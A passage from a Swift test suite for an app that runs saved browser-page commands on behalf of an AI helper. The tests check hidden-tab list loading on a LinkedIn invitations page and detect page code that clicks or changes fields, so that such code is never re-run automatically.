        stopSignal.onStop { calledHandlers.append("added after stop") }
        #expect(calledHandlers == ["kept", "added after stop"])
    }

    @Test func whetherABackgroundRunMayHaveMissedPartOfThePageAndWhatTheFrontShows() {
        var background = KitCommandResult(outcome: .done, summary: "", standardOutput: "{\"count\":9}")
        background.ranInBackgroundTab = true
        #expect(!KitPageCodeRules.mayHaveMissedWhileHidden(background, placement: .background))
        background.loadedWhileHidden = true
        #expect(KitPageCodeRules.mayHaveMissedWhileHidden(background, placement: .background))
        #expect(!KitPageCodeRules.mayHaveMissedWhileHidden(background, placement: .backgroundConfirmed))
        var unfinished = background
        unfinished.listLoadingProblem = "31 loaded"
        #expect(KitPageCodeRules.mayHaveMissedWhileHidden(unfinished, placement: .backgroundConfirmed))
        var failed = KitCommandResult(outcome: .failed, summary: "li didn't appear", isTheCodesFault: true)
        failed.ranInBackgroundTab = true
        #expect(KitPageCodeRules.mayHaveMissedWhileHidden(failed, placement: .backgroundConfirmed))
        var front = background
        front.ranInBackgroundTab = false
        #expect(!KitPageCodeRules.mayHaveMissedWhileHidden(front, placement: .background))

        let shownWithMore = KitCommandResult(outcome: .done, summary: "", standardOutput: "{\"count\":32}")
        let shownSame = KitCommandResult(outcome: .done, summary: "", standardOutput: "{\"count\":9}")
        #expect(KitPageCodeRules.placementLesson(backgroundResult: background, shownResult: shownWithMore) == .needsShowing)
        #expect(KitPageCodeRules.placementLesson(backgroundResult: background, shownResult: shownSame) == .worksInBackground)
        #expect(KitPageCodeRules.placementLesson(backgroundResult: failed, shownResult: shownWithMore) == .needsShowing)
        #expect(KitPageCodeRules.placementLesson(backgroundResult: background, shownResult: failed) == nil)
        // Its window was behind others, so out of sight too: it tells nothing.
        var shownButHidden = shownWithMore
        shownButHidden.loadedWhileHidden = true
        #expect(KitPageCodeRules.placementLesson(backgroundResult: background, shownResult: shownButHidden) == nil)
    }

    private static func hiddenListAnswer(count: Int, loadedWhileHidden: Bool) -> Result<[String: Any], Error> {
        .success([
            "resultJSON": "{\"count\":\(count)}",
            "loadedMore": true,
            "loadedWhileHidden": loadedWhileHidden,
            "lists": [["count": count, "complete": true]],
        ])
    }

    @Test func aListLoadedOutOfSightIsCheckedOnceShownApartAndAPageThatNeedsShowingIsShownAfter() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true, pageAddress: Self.invitationsAddress)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        // An extension older than the visibility helper.
        channel.extensionVersion = KitPageCodeRules.minimumExtensionVersionForCheckedPageCode
        channel.queuedAnswers = [Self.hiddenListAnswer(count: 9, loadedWhileHidden: true), Self.hiddenListAnswer(count: 32, loadedWhileHidden: false)]
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        var progressLines: [String] = []
        let result = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"), onProgress: { progressLines.append($0) })
        #expect(result.standardOutput == "{\"count\":32}")
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, true])
        #expect(channel.closedTabIdentifiers.count == 2)
        #expect(progressLines == ["in a background tab", "once more in a small window of its own, without taking focus, to see whether the tab being out of sight cost part of the page"])
        #expect(channel.broughtToFront.isEmpty)
        // Learnt without the visibility helper (this extension is older): shown apart until a run with the helper is tried.
        #expect(library.pagePlacement(of: Self.reference) == .shownApartUntilTriedWithTheHelper)

        channel.queuedAnswers = [Self.hiddenListAnswer(count: 32, loadedWhileHidden: false)]
        var laterProgressLines: [String] = []
        _ = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"), onProgress: { laterProgressLines.append($0) })
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, true, true])
        #expect(laterProgressLines == ["in a small window of its own, without taking focus: its page loads its list only while it's shown"])
        #expect(channel.broughtToFront.isEmpty)
        #expect(channel.openedAddresses.isEmpty)

        // Saved again, it is found out again.
        try library.writeCommand(Self.pageCommand(pageAddress: Self.invitationsAddress), script: "return 1;", kitMarkdown: nil, inKitSlug: "linkedin")
        #expect(library.pagePlacement(of: Self.reference) == .background)
    }

    @Test func aBackgroundRunThatGetsWhatShowingGetsStaysInTheBackground() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true, pageAddress: Self.invitationsAddress)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.queuedAnswers = [Self.hiddenListAnswer(count: 9, loadedWhileHidden: true), Self.hiddenListAnswer(count: 9, loadedWhileHidden: false)]
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        _ = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(library.pagePlacement(of: Self.reference) == .backgroundConfirmed)

        channel.queuedAnswers = [Self.hiddenListAnswer(count: 9, loadedWhileHidden: true)]
        let secondResult = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(secondResult.ranInBackgroundTab)
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, true, false])
    }

    @Test func theCompletenessCheckLoadsTheWholePageShownApartWithoutBringingTheBrowserForward() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.frontmostProcessIdentifier = 999
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        let result = await runner.run(
            code: "return 1;", of: Self.pageCommand(pageAddress: Self.invitationsAddress), in: Self.linkedInKit,
            reference: Self.reference, inputs: [:], loadsWholePageFirst: true, stopSignal: KitRunStopSignal()
        )
        #expect(!result.ranInBackgroundTab)
        #expect(channel.openTabRequests.first?["shownApart"] as? Bool == true)
        #expect(channel.broughtToFront.isEmpty)
        #expect(channel.sentFields.first?["loadWholePageFirst"] as? Bool == true)
        #expect(channel.closedTabIdentifiers.count == 1)
    }

    @Test func anInspectedAddressOpensInTheBackgroundAndIsClosedAfter() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        let inspection = await runner.inspectPage(opening: URL(string: Self.invitationsAddress), within: nil, stopSignal: KitRunStopSignal())
        guard case .outline = inspection else {
            Issue.record("expected an outline, got \(inspection)")
            return
        }
        #expect(channel.sentRequestTypes == ["openTab", "pageOutline", "closeTab"])
        #expect(channel.openTabRequests.first?["shownApart"] as? Bool == false)
        #expect(channel.sentOutlineFields.first?["tabId"] as? Int != nil)

        // Loading it all first scrolls it, so it's shown apart.
        _ = await runner.inspectPage(opening: URL(string: Self.invitationsAddress), within: nil, loadsWholePageFirst: true, stopSignal: KitRunStopSignal())
        #expect(channel.openTabRequests.last?["shownApart"] as? Bool == true)
        #expect(channel.broughtToFront.isEmpty)
    }

    @Test func aShownRunWhoseWindowWasOutOfSightTooTeachesNothing() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true, pageAddress: Self.invitationsAddress)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.queuedAnswers = [Self.hiddenListAnswer(count: 20, loadedWhileHidden: true), Self.hiddenListAnswer(count: 20, loadedWhileHidden: true)]
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        let result = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(result.loadedWhileHidden)
        #expect(result.pagePlacementLesson == nil)
        #expect(library.pagePlacement(of: Self.reference) == .background)
    }

    @Test func aShownRunThatFailsLeavesTheBackgroundsResult() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.queuedAnswers = [
            Self.hiddenListAnswer(count: 20, loadedWhileHidden: true),
            .failure(BrowserExtensionBridgeError.extensionReported("the page code failed: list is null")),
        ]
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        let result = await runner.run(
            code: "return 1;", of: Self.pageCommand(pageAddress: Self.invitationsAddress), in: Self.linkedInKit,
            reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal()
        )
        #expect(result.outcome == .done)
        #expect(result.standardOutput == "{\"count\":20}")
        #expect(channel.closedTabIdentifiers.count == 2)
    }

    private static let listReadingPageCode = """
        const rows = document.querySelectorAll("li.invitation");
        rows[rows.length - 1].scrollIntoView();
        return Array.from(rows).map(row => row.textContent.trim());
        """

    private static let loadMoreClickingPageCode = """
        const loadMoreButton = document.querySelector("button.load-more");
        if (loadMoreButton) { loadMoreButton.click(); }
        return Array.from(document.querySelectorAll("li.invitation")).map(row => row.textContent.trim());
        """

    @Test func listReadingCodeMayRunAgain() {
        #expect(!KitPageCodeRules.pageCodeMayChangeThePage(Self.listReadingPageCode))
        #expect(KitPageCodeRules.mayRunPageCodeAgainAutomatically(Self.listReadingPageCode))
    }

    @Test func clickingCodeIsNotRunAgain() {
        #expect(KitPageCodeRules.pageCodeMayChangeThePage("button.click();"))
        #expect(KitPageCodeRules.pageCodeMayChangeThePage("button.click ();"))
        #expect(!KitPageCodeRules.mayRunPageCodeAgainAutomatically("button.click();"))
    }

    @Test func valueSettingCodeIsNotRunAgain() {
        #expect(KitPageCodeRules.pageCodeMayChangeThePage("input.value = x;"))
        #expect(KitPageCodeRules.pageCodeMayChangeThePage("input.value= x;"))
        #expect(KitPageCodeRules.pageCodeMayChangeThePage("box.checked = true;"))
        #expect(!KitPageCodeRules.mayRunPageCodeAgainAutomatically("input.value = x;"))
    }

    /// A property name built at run time can't be read from the text, so
    /// it counts as changing the page (it needs Full, and never runs twice).
    @Test func aComputedPropertyNameCountsAsChangingThePage() {
        let computedNames = [
            "element[\"cl\" + \"ick\"](); return 1;",
            "element['cli' +'ck'](); return 1;",
            "element[`cl${\"ick\"}`](); return 1;",
            "input[\"val\" + \"ue\"] = \"x\"; return 1;",
            "const pressName = \"cl\" + \"ick\"; element[pressName](); return 1;",
        ]
        for pageCode in computedNames {
            #expect(KitPageCodeRules.pageCodeMayChangeThePage(pageCode), "\(pageCode)")
            #expect(!KitPageCodeRules.mayRunPageCodeAgainAutomatically(pageCode), "\(pageCode)")
        }
        // Reading by an index still reads.
        #expect(!KitPageCodeRules.pageCodeMayChangeThePage("return rows[index + 1].textContent + rows[0].textContent;"))
        #expect(!KitPageCodeRules.pageCodeMayChangeThePage("return row.querySelector(\"a[href]\").href;"))
    }

    @Test func comparingAValueDoesNotChangeThePage() {
        #expect(!KitPageCodeRules.pageCodeMayChangeThePage("if (input.value === \"x\") { return 1; }"))
        #expect(!KitPageCodeRules.pageCodeMayChangeThePage("if (a.value==b) { return 1; }"))
        #expect(!KitPageCodeRules.pageCodeMayChangeThePage("if (box.checked == true) { return 1; }"))
    }

    @Test func theOtherCallsThatChangeAPageAreCaught() {
        for pageCode in ["form.submit();", "form.requestSubmit ();", "el.dispatchEvent(event);", "document.execCommand(\"insertText\");", "form.reset();"] {
            #expect(KitPageCodeRules.pageCodeMayChangeThePage(pageCode))
            #expect(KitPageCodeRules.pageCodeChangesMoreThanClicks(pageCode))
        }
        #expect(!KitPageCodeRules.pageCodeChangesMoreThanClicks("button.click();"))
    }

    @Test func codeThatPressesAnythingIsNeverRunAgainEvenWhenItDeclaresOutputs() {
        let neverRunAgain = [
            Self.loadMoreClickingPageCode,
            "rows.forEach((row) => row.querySelector('button.withdraw').click()); return rows.length;",
            "element[\"click\"](); return 1;",
            "element.click.call(element); return 1;",
            "select.selectedIndex = 2; return 1;",
            "option.selected = true; return 1;",
            "form.requestSubmit(); return 1;",
            // Named as words, not only as a call.
            "element.onclick(); return 1;",
            "element.onclick.call(element); return 1;",
            "form[\"submit\"](); return 1;",
            "form.submit.call(form); return 1;",
            "form[\"requestSubmit\"](); return 1;",
            "element[\"dispatchEvent\"](event); return 1;",
            "element.dispatchEvent.call(element, event); return 1;",
            "input.setAttribute(\"value\", \"x\"); return 1;",
            // Any assignment to a field's value, checked or selected state.
            "input.value += \"x\"; return 1;",
            "input.value ??= \"x\"; return 1;",
            "box.checked ||= true; return 1;",
            "select.selectedIndex -= 1; return 1;",
            "input[\"value\"] = \"x\"; return 1;",
            // Setting a property another way.
            "Object.assign(input, {value: \"x\"}); return 1;",
            "Reflect.set(input, \"value\", \"x\"); return 1;",
            "Object.defineProperty(input, \"value\", { value: \"x\" }); return 1;",
        ]
        for pageCode in neverRunAgain {
            #expect(!KitPageCodeRules.mayRunPageCodeAgainAutomatically(pageCode), "\(pageCode)")
            #expect(!KitPageCodeRules.mayRunPageCodeAgainAutomatically(pageCode, declaresOutputs: true), "\(pageCode)")
        }
        #expect(KitPageCodeRules.mayRunPageCodeAgainAutomatically("const { items } = await elfhub.loadAll('li.invitation'); return items.length;"))
        #expect(KitPageCodeRules.mayRunPageCodeAgainAutomatically("if (select.selectedIndex === 2) { return 1; }"))
        #expect(KitPageCodeRules.mayRunPageCodeAgainAutomatically("return document.querySelectorAll('[onclick]').length;"))
        // Comparisons and reads of the same names don't count.
        #expect(KitPageCodeRules.mayRunPageCodeAgainAutomatically("if (input.value !== \"x\" && box.checked != true && option.selected == false) { return 1; }"))
        #expect(KitPageCodeRules.mayRunPageCodeAgainAutomatically("return input.value.length <= 3 ? row.textContent.trim() : row.innerText;"))
    }

    @Test func aCommandThatWithdrawsInvitationsRunsOnceEvenWhenItLoadedItsListOutOfSight() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.queuedAnswers = [Self.hiddenListAnswer(count: 5, loadedWhileHidden: true), Self.hiddenListAnswer(count: 5, loadedWhileHidden: false)]
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        let withdrawingCode = "const { items } = await elfhub.loadAll('li.invitation'); items.forEach((item) => item.querySelector('button.withdraw').click()); return { count: items.length };"
        let result = await runner.run(
            code: withdrawingCode, of: Self.pageCommand(pageAddress: Self.invitationsAddress, outputs: "how many were withdrawn"),
            in: Self.linkedInKit, reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal()
        )
        #expect(result.standardOutput == "{\"count\":5}")
        #expect(channel.sentFields.count == 1)
        #expect(channel.openTabRequests.count == 1)
    }

    @Test func aFailedBackgroundRunOfClickingCodeIsNotRunAgainAndKeepsItsResult() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.queuedAnswers = [.failure(BrowserExtensionBridgeError.extensionReported("the page code failed: list is null"))]
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        let result = await runner.run(
            code: "document.querySelector('form').requestSubmit(); return 1;", of: Self.pageCommand(pageAddress: Self.invitationsAddress),
            in: Self.linkedInKit, reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal()
        )
        #expect(result.outcome == .failed)
        #expect(channel.sentFields.count == 1)
        #expect(channel.openTabRequests.count == 1)
    }

    @Test func aListThatStoppedOutOfSightIsntRepairedAndTheElfIsToldWhy() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true, pageAddress: Self.invitationsAddress)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        let unfinishedHiddenLoad: Result<[String: Any], Error> = .success([
            "resultJSON": "{\"count\":20}", "loadedMore": true, "loadedWhileHidden": true,
            "lists": [["count": 20, "complete": false, "reason": "out of time while the list still grew", "shownCount": 31]],
        ])
        channel.queuedAnswers = [unfinishedHiddenLoad, unfinishedHiddenLoad]
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        var requestedRepairs: [KitRepairRequest] = []
        var reportedActivities: [SavedKitActivity] = []
        let tool = KitTool(
            library: library, runner: runner, auditor: nil, learnsCommandsAutomatically: true,
            isActionModeEnabled: { true }, hasAccessibilityPermission: { false }, screenWork: nil,
            reportKitActivity: { reportedActivities.append($0) },
            requestRepair: { requestedRepairs.append($0); return true }
        )
        let outcome = try await tool.run(argumentsJSON: #"{"command":"linkedin/accept-invitations"}"#, context: toolContext)
        #expect(!outcome.isFailure)
        #expect(outcome.resultText.contains(KitCompletenessRules.outOfSightWarning))
        #expect(requestedRepairs.isEmpty)
        #expect(reportedActivities.last?.progressLines.contains("the page was out of sight, so the list may be incomplete") == true)

        // Nor can the Elf have it repaired in the same request with
        // fix_command, which isn't counted as a failed run either.
        let fixCommandTool = FixCommandTool(library: library, requestRepair: { requestedRepairs.append($0); return true })
        let fixArguments = #"{"command":"linkedin/accept-invitations","problem":"it loaded 20 of 31"}"#
        let failedRunsBefore = library.runStats(forKitSlug: "linkedin")["accept-invitations"]?.failedRuns ?? 0
        let refusedFix = try await fixCommandTool.run(argumentsJSON: fixArguments, context: toolContext)
        #expect(refusedFix.isFailure)
        #expect(refusedFix.resultText == FixCommandTool.outOfSightRefusal(try #require(KitCommandReference("linkedin/accept-invitations"))))
        #expect(requestedRepairs.isEmpty)
        #expect((library.runStats(forKitSlug: "linkedin")["accept-invitations"]?.failedRuns ?? 0) == failedRunsBefore)
        // In a later request (the user said the answer was wrong), it is.
        let (laterToolContext, cleanUpLaterContext) = try Self.makeToolContext()
        defer { cleanUpLaterContext() }
        #expect(!(try await fixCommandTool.run(argumentsJSON: fixArguments, context: laterToolContext)).isFailure)
        #expect(requestedRepairs.count == 1)

        // A save checked while the page was out of sight isn't blamed on the code.
        var hiddenTrial = KitCommandResult(outcome: .done, summary: "", standardOutput: "{\"count\":20}", listLoadingProblem: "20 loaded")
        hiddenTrial.loadedWhileHidden = true
        let refused = SaveCommandTool.completenessChecked(asLoaded: hiddenTrial, wholePageLoaded: hiddenTrial)
        #expect(refused.outcome == .failed)
        #expect(refused.summary.contains("out of sight"))
    }

    private static func unfinishedHiddenListAnswer(count: Int) -> Result<[String: Any], Error> {
        .success([
            "resultJSON": "{\"count\":\(count)}", "loadedMore": true, "loadedWhileHidden": true,
            "lists": [["count": count, "complete": false, "reason": "it stopped growing while the page was out of sight", "shownCount": 31]],
        ])
    }

    /// A list that stopped out of sight, from a tab that had the extension's visibility helper.
    private static func unfinishedListAnswerWithTheHelper(count: Int, shownCount: Int? = 31) -> Result<[String: Any], Error> {
        var listOutcome: [String: Any] = ["count": count, "complete": false, "reason": "it stopped growing while the page was out of sight"]
        if let shownCount { listOutcome["shownCount"] = shownCount }
        return .success([
            "resultJSON": "{\"count\":\(count)}", "loadedMore": true, "loadedWhileHidden": true, "visibilityHelper": true,
            "lists": [listOutcome],
        ])
    }

    private static let smallWindowBounds: [String: Any] = ["left": 1000, "top": 400, "width": 480, "height": 640]

    @Test func raiseIsTriedOnlyAfterTheHelperFellShort() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.shownApartWindowBounds = Self.smallWindowBounds
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        var progressLines: [String] = []
        func runInvitations(code: String = "return 1;") async -> KitCommandResult {
            await runner.run(
                code: code, of: Self.pageCommand(pageAddress: Self.invitationsAddress), in: Self.linkedInKit,
                reference: Self.reference, inputs: [:], stopSignal: KitRunStopSignal(), onProgress: { progressLines.append($0) }
            )
        }

        // With the helper, the list still stopped out of sight: the shown-apart run gets its window lifted when covered,
        // before its code runs.
        channel.queuedAnswers = [Self.unfinishedListAnswerWithTheHelper(count: 20), Self.hiddenListAnswer(count: 31, loadedWhileHidden: false)]
        let helperFellShort = await runInvitations()
        #expect(helperFellShort.standardOutput == "{\"count\":31}")
        #expect(channel.raiseRequests.count == 1)
        #expect(channel.raiseRequests.first?.browser == FakeKitPageCodeChannel.chrome)
        #expect(channel.raiseRequests.first?.window == KitPageShownApartWindow(
            frame: CGRect(x: 1000, y: 400, width: 480, height: 640), title: "Invitations | LinkedIn"))
        #expect(channel.sentRequestTypes == ["openTab", "runPageCode", "closeTab", "openTab", "runPageCode", "closeTab"])
        #expect(progressLines.contains("its small window was behind other windows, so it was lifted above them, without bringing the browser forward"))

        // Not covered: asked, nothing said.
        channel.shownApartWindowIsCovered = false
        progressLines = []
        channel.queuedAnswers = [Self.unfinishedListAnswerWithTheHelper(count: 20), Self.hiddenListAnswer(count: 31, loadedWhileHidden: false)]
        _ = await runInvitations()
        #expect(channel.raiseRequests.count == 2)
        #expect(!progressLines.contains { $0.contains("lifted above them") })
        channel.shownApartWindowIsCovered = true

        // Without the helper (an older extension), the same shortfall gets the shown-apart run but no lift.
        channel.queuedAnswers = [Self.unfinishedHiddenListAnswer(count: 20), Self.hiddenListAnswer(count: 31, loadedWhileHidden: false)]
        _ = await runInvitations()
        #expect(channel.raiseRequests.count == 2)

        // A list the helper loaded to its end isn't short: no lift (whatever the comparison run does).
        channel.queuedAnswers = [
            .success(["resultJSON": "{\"count\":31}", "loadedMore": true, "loadedWhileHidden": true, "visibilityHelper": true,
                      "lists": [["count": 31, "complete": true]]]),
            Self.hiddenListAnswer(count: 31, loadedWhileHidden: false),
        ]
        _ = await runInvitations()
        #expect(channel.raiseRequests.count == 2)

        // An extension that doesn't say where its window went: nothing to lift.
        channel.shownApartWindowBounds = nil
        channel.queuedAnswers = [Self.unfinishedListAnswerWithTheHelper(count: 20), Self.hiddenListAnswer(count: 31, loadedWhileHidden: false)]
        _ = await runInvitations()
        #expect(channel.raiseRequests.count == 2)
    }

    /// A list loaded out of sight in a tab that had the visibility helper, ended by itself at `count`, on a page that
    /// shows `shownCount` (nil: it shows none).
    private static func listAnswerWithTheHelper(count: Int, shownCount: Int?) -> Result<[String: Any], Error> {
        var listOutcome: [String: Any] = ["count": count, "complete": true, "reason": "nothing more came after its last item"]
        if let shownCount { listOutcome["shownCount"] = shownCount }
        return .success([
            "resultJSON": "{\"count\":\(count)}", "loadedMore": true, "loadedWhileHidden": true, "visibilityHelper": true,
            "lists": [listOutcome],
        ])
    }

    @Test func aFullListWithTheHelperIsLearnedAsWorksInBackground() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true, pageAddress: Self.invitationsAddress)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.extensionVersion = KitPageCodeRules.minimumExtensionVersionForVisibilityHelper
        // Found to need showing before the extension had its helper (the 20 of 31 LinkedIn invitations).
        library.recordPagePlacementLesson(.needsShowing, of: Self.reference)
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })

        // Tried once more in the background, now with the helper: all 31 the page shows, twice over, and no window shown.
        channel.queuedAnswers = [Self.listAnswerWithTheHelper(count: 31, shownCount: 31), Self.listAnswerWithTheHelper(count: 31, shownCount: 31)]
        var progressLines: [String] = []
        let result = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"), onProgress: { progressLines.append($0) })
        #expect(result.outcome == .done)
        #expect(result.standardOutput == "{\"count\":31}")
        #expect(!result.mayBeIncomplete)
        #expect(channel.sentRequestTypes == ["openTab", "runPageCode", "closeTab", "openTab", "runPageCode", "closeTab"])
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, false])
        // The kit's own sites go with it: only a page on one of them gets the extension's visibility helper.
        #expect(channel.openTabRequests.map { $0["siteHosts"] as? [String] } == [["www.linkedin.com"], ["www.linkedin.com"]])
        #expect(progressLines == [
            "in a background tab",
            "once more in a background tab, to see that its whole list comes the same way again",
            "its whole list loaded in the background twice, with the page reading as on screen",
        ])
        #expect(library.pagePlacement(of: Self.reference) == .backgroundConfirmed)

        // From then on, in the background once, without the comparison.
        channel.queuedAnswers = [Self.listAnswerWithTheHelper(count: 31, shownCount: 31)]
        _ = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, false, false])

        // A command not found out yet learns the same from two background runs.
        library.recordPagePlacementLesson(nil, of: Self.reference)
        channel.queuedAnswers = [Self.listAnswerWithTheHelper(count: 31, shownCount: 31), Self.listAnswerWithTheHelper(count: 31, shownCount: 31)]
        _ = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, false, false, false, false])
        #expect(library.pagePlacement(of: Self.reference) == .backgroundConfirmed)

        // A page that shows no count can't say the list is whole: it's still compared shown apart.
        library.recordPagePlacementLesson(nil, of: Self.reference)
        channel.queuedAnswers = [Self.listAnswerWithTheHelper(count: 31, shownCount: nil), Self.hiddenListAnswer(count: 31, loadedWhileHidden: false)]
        _ = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, false, false, false, false, false, true])
        #expect(library.pagePlacement(of: Self.reference) == .backgroundConfirmed)

        // With an extension older than the helper, a command found to need showing still opens shown apart at once.
        library.recordPagePlacementLesson(.needsShowing, of: Self.reference)
        channel.extensionVersion = KitPageCodeRules.minimumExtensionVersionForCheckedPageCode
        channel.queuedAnswers = [Self.hiddenListAnswer(count: 31, loadedWhileHidden: false)]
        _ = await runner.run(Self.reference, inputs: [:], startedBy: .elf(name: "Pip"))
        #expect(channel.openTabRequests.last?["shownApart"] as? Bool == true)
        #expect(channel.openTabRequests.count == 8)
        #expect(library.pagePlacement(of: Self.reference) == .shownApartUntilTriedWithTheHelper)

        // The page's own count against the list: reached, short, or unknown.
        #expect(KitPageCodeRules.listCountVerdict(fromListOutcomes: [["count": 31, "complete": true, "shownCount": 31]]) == .reachedThePagesCount)
        #expect(KitPageCodeRules.listCountVerdict(fromListOutcomes: [["count": 20, "complete": true, "shownCount": 31]]) == .shortOfThePagesCount)
        #expect(KitPageCodeRules.listCountVerdict(fromListOutcomes: [
            ["count": 31, "complete": true, "shownCount": 31], ["count": 4, "complete": true, "shownCount": 9],
        ]) == .shortOfThePagesCount)
        #expect(KitPageCodeRules.listCountVerdict(fromListOutcomes: [["count": 31, "complete": true]]) == .unknown)
        #expect(KitPageCodeRules.listCountVerdict(fromListOutcomes: [
            ["count": 31, "complete": true, "shownCount": 31], ["count": 4, "complete": true],
        ]) == .unknown)
        #expect(KitPageCodeRules.listCountVerdict(fromListOutcomes: []) == .unknown)
    }

    @Test func aShortListWithTheHelperStillOffersShowPage() async throws {
        let (library, rootURL) = try Self.makeLibraryWithPageCommand(isChecked: true, pageAddress: Self.invitationsAddress)
        defer { try? FileManager.default.removeItem(at: rootURL) }
        let (toolContext, cleanUpContext) = try Self.makeToolContext()
        defer { cleanUpContext() }
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.extensionVersion = KitPageCodeRules.minimumExtensionVersionForVisibilityHelper
        channel.shownApartWindowBounds = Self.smallWindowBounds
        // With the helper the list ended at 20 of the 31 the page shows; shown apart, even lifted, its window was still
        // out of sight.
        channel.queuedAnswers = [
            Self.listAnswerWithTheHelper(count: 20, shownCount: 31),
            .success(["resultJSON": "{\"count\":20}", "loadedMore": true, "loadedWhileHidden": true,
                      "lists": [["count": 20, "complete": true, "reason": "nothing more came after its last item", "shownCount": 31]]]),
        ]
        let runner = KitCommandRunner(library: library, sessionRegistry: nil, isActionModeEnabled: { true }, hasAccessibilityPermission: { true }, pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }), recordAuditEntry: { _ in })
        var requestedRepairs: [KitRepairRequest] = []
        let tool = KitTool(
            library: library, runner: runner, auditor: nil, learnsCommandsAutomatically: true,
            isActionModeEnabled: { true }, hasAccessibilityPermission: { false }, screenWork: nil,
            reportKitActivity: { _ in },
            requestRepair: { requestedRepairs.append($0); return true }
        )
        let outcome = try await tool.run(argumentsJSON: #"{"command":"linkedin/accept-invitations"}"#, context: toolContext)
        #expect(!outcome.isFailure)
        // The Elf is told the site loads the rest only on screen, and to offer show_page; nothing is repaired or learnt.
        #expect(outcome.resultText.contains(KitCompletenessRules.outOfSightWarning))
        #expect(KitCompletenessRules.outOfSightWarning.contains("show_page: true"))
        #expect(requestedRepairs.isEmpty)
        #expect(channel.openTabRequests.map { $0["shownApart"] as? Bool } == [false, true])
        #expect(channel.raiseRequests.count == 1)
        #expect(library.pagePlacement(of: Self.reference) == .background)

        // Shown apart it got all 31: it needs showing even with the helper, and is shown apart from then on.
        channel.queuedAnswers = [Self.listAnswerWithTheHelper(count: 20, shownCount: 31), Self.hiddenListAnswer(count: 31, loadedWhileHidden: false)]
        _ = try await tool.run(argumentsJSON: #"{"command":"linkedin/accept-invitations"}"#, context: toolContext)
        #expect(library.pagePlacement(of: Self.reference) == .shownApart)

        var withTheHelper = KitCommandResult(outcome: .done, summary: "", standardOutput: "{\"count\":20}")
        withTheHelper.ranInBackgroundTab = true
        withTheHelper.ranWithVisibilityHelper = true
        withTheHelper.loadedWhileHidden = true
        let shownWithMore = KitCommandResult(outcome: .done, summary: "", standardOutput: "{\"count\":31}")
